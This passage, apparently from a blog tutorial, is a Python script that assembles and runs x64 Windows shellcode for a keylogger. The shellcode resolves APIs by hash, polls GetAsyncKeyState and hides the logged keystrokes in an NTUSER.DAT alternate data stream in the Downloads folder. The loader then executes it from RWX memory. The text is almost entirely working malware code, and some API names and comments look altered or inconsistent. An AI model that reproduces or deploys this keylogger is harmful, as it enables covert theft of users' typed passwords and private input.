	"   add   edi, ecx       ;"
	"   mov   edi, DWORD PTR DS:[rbx+rdi]                  ;"
    "   add   rdi, rbx                  ;"              #   Export Table Directory VMA
    "   mov   cl,0x20                   ;"
    "   mov   eax, DWORD PTR DS:[rdi+rcx]            ;" #   AddressOfNames RVA
    "   xor   rcx, rcx                  ;"
    "   mov   ecx, DWORD PTR DS:[rdi+0x18]           ;" #   NumberOfNames (Number of exported symbols)
    "   add   rax, rbx                  ;"              #   AddressOfNames VMA
    "   mov   [rbp-8], rax              ;"              #   Save AddressOfNames VMA for later
	
	 " find_function_loop:                "             #
    "   jrcxz find_function_finished    ;"              #   Jump to the end if RCX is 0
    "   dec   rcx                       ;"              #   Decrement our names counter
    "   mov   rax, [rbp-8]              ;"              #   Restore AddressOfNames VMA
    "   mov   esi, DWORD PTR DS:[rax+rcx*4]          ;" #   Get the RVA of the symbol name using its index
    "   add   rsi, rbx                  ;"              #   Set RSI to the VMA of the current symbol name
	
	" compute_hash:                      "              #
    "   xor   rax, rax                  ;"              #   NULL RAX
    "   cqo                             ;"              #   NULL RDX
    "   cld                             ;"              #   Clear direction

    " compute_hash_again:                "              #
    "   lodsb                           ;"              #   Load the next byte from esi into al
    "   test  al, al                    ;"              #   Check for NULL terminator
    "   jz    compute_hash_finished     ;"              #   If the ZF is set, we've hit the NULL term
    "   ror   rdx, 0x0d                 ;"              #   Rotate RDX 13 bits to the right
    "   add   rdx, rax                  ;"              #   Add the new byte to the accumulator
    "   jmp   compute_hash_again        ;"              #   Next iteration

    " compute_hash_finished:             "              #
	
	" find_function_compare:             "              #
    "   cmp   rdx, [rsp+0x48]           ;"              #   Compare the computed hash with the requested hash ***
    "   jnz   find_function_loop        ;"              #   If it doesn't match go back to find_function_loop
    "   mov   edx, [rdi+0x24]           ;"              #   AddressOfNameOrdinals RVA
    "   add   rdx, rbx                  ;"              #   AddressOfNameOrdinals VMA
    "   mov   cx,  [rdx+2*rcx]          ;"              #   Extrapolate the function's ordinal
    "   mov   edx, [rdi+0x1c]           ;"              #   AddressOfFunctions RVA
    "   add   rdx, rbx                  ;"              #   AddressOfFunctions VMA
    "   mov   eax, DWORD PTR DS:[rdx+4*rcx]          ;" #   Get the function RVA
    "   add   rax, rbx                  ;"              #   Get the function VMA
    "   mov   [rsp+0x38], rax           ;"              #   OverLog stack version of eax from pushad *** double of 1c from 32bits version

	
	" find_function_finished:            "              #
    "   pop rdi                           ;"            #   Restore registers
	"   pop rsi                           ;"
	"   pop rbp                           ;"
	"   pop rsp                           ;"
	"   pop rbx                           ;"
	"   pop rdx                           ;"
	"   pop rcx                           ;"
	"   pop rax                           ;"
    "   ret                             ;"              #
	

" resolve_symbols_kernel32:              "
    "   mov r8, 0xc6042601260a288d  ;"                  #   LoadLibraryA hash
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x10], rax           ;"              #   Save LoadLibrary address for later usage
	
	"   mov r8, 0x44f827213707f084        ;"            #   CreateFileA hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x18], rax           ;"              #   Save CreateFileA address for later usage
	
	"   mov r8, 0x5042880e306509f        ;"             #   LogFile hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x20], rax           ;"              #   Save LogFile address for later usage
	
	"   mov r8, 0x5aa2cb1730b8cd2        ;"             #   TerminateProcess hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x28], rax           ;"              #   Save TerminateProcess address for later usage
	
	"   mov r8, 0x3281940d8053070        ;"             #   Sleep hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x38], rax           ;"              #   Save Sleep address for later usage (rbp+30 belongs to threadstart address, so skippe dit)
	
    "   mov r8, 0x45d228a13007f0c5        ;"            #   GetLastError hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x40], rax           ;"              #   Save GetLastError address for later usage
	
	"   mov r8, 0x26032f11558be8d5        ;"            #   GetCurrentProcess hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
	"   call rax				       ;"	            #   Call GetCurrentProcess
    "   mov   [rbp+0x48], rax           ;"              #   Save GetCurrentProcess handle for later usage

	

" resolve_symbols_advapi32:              "
	
	"   xor rcx, rcx     ;"
	"   push rcx                           ;"  
	"   push rcx                           ;"           #   Needed for x64 stack alignment convention
    "   mov rcx, 0xFFFFFFFF93939BD2                ;"
	"   neg rcx                           ;"
	"   push rcx                           ;"
	"   mov rcx, 0x3233697061766461		;"
	"   push rcx                           ;"
	"   mov rcx, rsp                       ;"           #   advapi32.dll ***
    "   sub rsp, 0x20    ;"
	"   call  [rbp+0x10]                   ;"           #   call LoadLibraryA
	
	
	"   mov rbx, rax           ;"
    "   mov r8, 0xe5942e41738a78cd        ;"            #   OpenProcessToken hash ***
	"   push r8                           ;"            #   
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x50], rax           ;"              #   Save OpenProcessToken address for later usage



" resolve_symbols_userenv:              "
	
	"   xor rcx, rcx     ;"
	"   push rcx                           ;" 
    "   mov rcx, 0xFFFFFFFFFF93939C                ;"
	"   neg rcx                           ;"
	"   push rcx                           ;"
	"   mov rcx, 0x2e766e6572657375		;"
	"   push rcx                           ;"
	"   mov rcx, rsp                       ;"           #   userenv.dll ***
    "   sub rsp, 0x20    ;"
	"   call  [rbp+0x10]                   ;"           #   call LoadLibraryA
	
	
	"   mov rbx, rax           ;"
    "   mov r8, 0xfee6cec9c31b56ae        ;"            #   ExpandEnvironmentStringsForUserA hash ***
	"   push r8                           ;"            #   
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x58], rax           ;"              #   Save ExpandEnvironmentStringsForUserA address for later usage







" resolve_symbol_user32: "
	"   xor rcx, rcx     ;"
	"   push rcx                           ;"
	"   mov rcx, 0xFFFFFFFFFFFF9394          ;"
	"   neg rcx                           ;"
	"   push rcx                           ;"
    "   mov rcx, 0x642e323372657375          ;"
	"   push rcx                           ;"	
	"   mov rcx, rsp                       ;"           #   user32.dll
	"   sub rsp, 0x20    ;"
	"   call  [rbp+0x10]                   ;"           #   call LoadLibraryA
	"   mov   rbx, rax                  ;"              #   Move user32.dll base to EBX in order to resolve funtions from it
	
	
	"   mov r8, 0xa61a25b1850a34c8        ;"            #   GetAsyncKeyState hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x60], rax           ;"              #   Save GetAsyncKeyState address for later usage 
	
	"   mov r8, 0x67c2dd12e8a0887        ;"             #   MapVirtualKeyA hash ***
	"   push r8                           ;"
    "   call qword ptr [rbp+0x08]       ;"              #   Call find_function
    "   mov   [rbp+0x68], rax           ;"              #   Save MapVirtualKeyA address for later usage 
	
	
	

" Obtain_Process_Token:              "
	"   mov rcx,  [rbp+0x48]           ;"               #   Current Process Handle
	"   xor rdx, rdx     ;"
	"   mov dl, 0xf                           ;"        #   TOKEN_IMPERSONATE | TOKEN_QUERY | TOKEN_DUPLICATE Mask
	"   lea r8, [rbp+0x70]                ;"	        #   Token Handle
	"   call qword ptr [rbp+0x50]       ;"              #   Call OpenProcessToken
	"   mov r8, [rbp+0x70]           ;"                 #   Actual Token
	


" Expand_Env_Var:              "
	"   xor rcx, rcx     ;"
	"   push rcx                           ;"
	"   mov rcx, r8           ;"                        #   hToken
	"   mov rdx, 0x41544144243a5441           ;"
	"   push rdx                           ;"
	"   mov rdx, 0x442e52455355544e           ;"
	"   push rdx                           ;"
	"   mov rdx, 0x5c7364616f6c6e77           ;"
	"   push rdx                           ;"
	"   mov rdx, 0x6f445c25454c4946           ;"
	"   push rdx                           ;"
	"   mov rdx, 0x4f52505245535525           ;"
	"   push rdx                           ;"
	"   mov rdx, rsp                       ;"	        #   lpSrc
	"   lea r8, [rbp+0x78]                 ;"	        #   lpDest -> to Log expanded string to
	"   xor r9, r9     ;"
	"   mov r9b, 0x4                           ;"
	"   shl r9, 0x4                          ;"	        #   dwSize -> Total size of the space to Log to; here 0x40bytes
	"   sub rsp, 0x20    ;"
	"   call qword ptr [rbp+0x58]       ;"              #   Call ExpandEnvironmentStringsForUserA
	



	"   xor rcx, rcx     ;"                 
	"   lea rcx, [rbp+0x78]                       ;"    #   lpFileName - %USERPROFILE%\Downloads\NTUSER.DAT:$DATA
	"   xor rdx, rdx     ;"
	"   push rdx                           ;"
	"   mov rdx, 0xFFFFFFFFFFFFFFFB          ;"
	"   not rdx                           ;"            #   dwDesiredAccess - 0x4 - FILE_APPEND_DATA
	"   mov r8,  0xFFFFFFFFFFFFFFFC        ;"
	"   not r8                           ;"             #   dwShareMode - 0x3 FILE_SHARE_READ|FILE_SHARE_Log
	"   xor r8, r8     ;"
	"   xor r9, r9     ;"
	"   push r9                           ;"            #   hTemplateFile - 0x0
	"   mov r9,  0xFFFFFFFFFFFFFFFD         ;"          
	"   not r9                           ;"
	"   push r9                           ;"            #   dwFlagsAndAttributes - 0x2 (FILE_ATTRIBUTE_HIDDEN)
	"   sub r9,  0xFFFFFFFFFFFFFFFE         ;"          #   ***equivalent of add 2
	"   push r9                           ;"            #   dwCreationDisposition - 0x4
	"   add r9,  0xFFFFFFFFFFFFFFFC         ;"          #   lpSecurityAttributes - 0x0
	"   sub rsp, 0x20    ;"
	"   call  [rbp+0x18]                   ;"           #   Call CreateFileA
	"   cmp rax,  0xFFFFFFFFFFFFFFFF         ;" 
	"   jz Exit    ;"		                            #   Exit if cant get a handle on file
	"   mov [rbp-0x30], rax           ;" 






" Pre:              "
	"   xor r14, r14     ;"
	"   xor r15, r15     ;"
	"   mov rcx, 0xFFFFFFFFFFFFFF01  ;"             
	"   neg rcx               ;"
" Capture:              "
	"   dec rcx               ;"
	"   mov r14, rcx     ;"
	"   jrcxz Pre    ;"
	"   call qword ptr [rbp+0x60]       ;"              #   Call GetAsyncKeyState
	"   mov rcx, r14     ;"
	"   cmp rax, r15            ;"
	"   jz Capture    ;"
	"   xor rdx, rdx     ;"
	"   mov dl, 0x2     ;"
	"   call qword ptr [rbp+0x68]       ;" 				#   Call MapVirtualKeyA
" Log:              "	
	"   mov rcx, [rbp-0x30]     ;" 			            #   File-ADS Handle
	"   mov [rbp-0x38], rax   ;"
	"   lea rdx, [rbp-0x38]   ;"
	"   xor r8, r8     ;"
	"   inc r8     ;"
	"   lea r9, [rbp-0x40]     ;"
	"   push r15     ;"
	"   push r15     ;"
	"   sub rsp, 0x20    ;"
	"   call qword ptr [rbp+0x20]       ;" 				#   Call LogFile
	"   cmp rax, r15            ;"
	"   jz Exit    ;"									#   Exit If Failure on Log
	"   mov [rbp-0x38], r15   ;"
	"   mov rcx, 0xFFFFFFFFFFFFFF4F ;"
	"   not rcx               ;"
	"   call qword ptr [rbp+0x38]       ;" 				#   Call Sleep
	"   mov rcx, r14     ;"
	"   jmp Capture    ;"

	
	"   call qword ptr [rbp+0x40]       ;" 				#   call getlasterror. just put it here for if needed
	
"Exit: "	
	"   xor rcx, rcx     ;"
	"   call qword ptr [rbp+0x28] ;" 					#   Call TerminateProcess
	

)


kernel32 = ctypes.windll.kernel32

kernel32.VirtualAlloc.restype = ctypes.c_void_p
kernel32.VirtualAlloc.argtypes = (
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_ulong,
    ctypes.c_ulong,
)

kernel32.RtlMoveMemory.restype = None
kernel32.RtlMoveMemory.argtypes = (
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_size_t,
)

kernel32.CreateThread.restype = ctypes.c_void_p
kernel32.CreateThread.argtypes = (
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_ulong,
    ctypes.POINTER(ctypes.c_ulong),
)

kernel32.WaitForSingleObject.argtypes = (
    ctypes.c_void_p,
    ctypes.c_ulong,
)


            # Initialize engine in X86-32bit mode
ks = Ks(KS_ARCH_X86, KS_MODE_64)

encoding, count = ks.asm(CODE)
print("Encoded %d instructions..." % count)


instructions = ""
for dec in encoding: 
    instructions += "\\x{0:02x}".format(int(dec)).rstrip("\n")
  
print("Opcodes = (\"" + instructions + "\")")
print ("Total bytes:", len(instructions))


sh = b""
for e in encoding:
    sh += struct.pack("B", e)
shellcode = bytearray(sh)

leng = len(shellcode)*4

ptr = kernel32.VirtualAlloc(None,
                            leng,
                            0x3000,
                            0x40)

buf = (ctypes.c_char * len(shellcode)).from_buffer(shellcode)

ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_void_p(ptr),
                                     buf,
                                     ctypes.c_size_t(len(shellcode)))

print("Shellcode located at address %s" % hex(ptr))
input("...ENTER TO EXECUTE SHELLCODE...")

ht = kernel32.CreateThread(None,
    0,
    ctypes.c_void_p(ptr),
    None,
    0,
    ctypes.byref(ctypes.c_ulong(0)))

ctypes.windll.kernel32.WaitForSingleObject(ctypes.c_void_p(ht), ctypes.c_ulong(-1))
{{< /highlight >}}
{{< /tab >}}

{{< /tabs >}}

